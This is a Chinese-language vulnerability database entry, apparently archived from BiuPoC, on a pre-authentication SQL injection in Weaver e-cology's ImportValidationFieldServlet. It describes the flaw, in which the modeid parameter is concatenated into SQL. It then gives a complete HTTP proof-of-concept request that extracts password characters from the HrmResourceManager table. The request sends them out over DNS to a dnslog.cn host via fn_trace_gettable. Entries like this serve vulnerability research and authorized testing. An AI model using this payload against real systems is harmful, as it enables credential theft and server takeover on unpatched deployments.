---
title: 泛微ecology ImportValidationFieldServlet 前台SQL注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: 泛微
product: 泛微ecology
published: '2024-09-25'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/5f28ee78-11e9-4641-982e-81409e26f50a
biupoc_url: https://poc.biu.life/ti/CWlPKzL09O_0TX4PJYSGHfiXRY-Nmls-ouUX2dEskxGbjimch3wEjylM0QSKzA_UpCpSHKzW2vLnQ7M9cHEU5MPIfbWYcPOt3VRhbqF4T_0IIMmnrylMbn3jtA
references: []
---

# 泛微ecology ImportValidationFieldServlet 前台SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CWlPKzL09O_0TX4PJYSGHfiXRY-Nmls-ouUX2dEskxGbjimch3wEjylM0QSKzA_UpCpSHKzW2vLnQ7M9cHEU5MPIfbWYcPOt3VRhbqF4T_0IIMmnrylMbn3jtA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：泛微ecology
- **收录日期**：2024-09-25
- **PoC 状态**：Public

## 描述

该漏洞存在于泛微e-cology的ImportValidationFieldServlet接口，该接口用于处理导入操作时字段的验证。其处理函数selectfieldData接收用户输入的modeid参数，直接拼接进行SQL语句执行，从而导致SQL注入漏洞。攻击者可利用该漏洞获取数据库敏感信息以及服务器控制权限。

## PoC

```http
POST /weaver/weaver.formmode.setup.ImportValidationFieldServlet/login HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

action=select&type=1&modeid=%27and-0%3D%27%27and-0%3E%28select-1from+fn_trace_gettable%28%27%5C%5C%27%2Bchar%28-%28select-unicode%28%7Bfn+substring%28password%2C1%2C1%29%7D%29from+HrmResourceManager%29%29%2B%271.666.xxxxx.dnslog.cn%5Cfoo.trc%27%2Cdefault%29%29and-0%3D%27&selfieldid=1&fieldids=1&rownum=1
```

独立文件：[`pocs/2024/2024_泛微ecology-importvalidationfieldservlet-前台sql注入漏洞.http`](../../pocs/2024/2024_泛微ecology-importvalidationfieldservlet-前台sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/5f28ee78-11e9-4641-982e-81409e26f50a
- 无
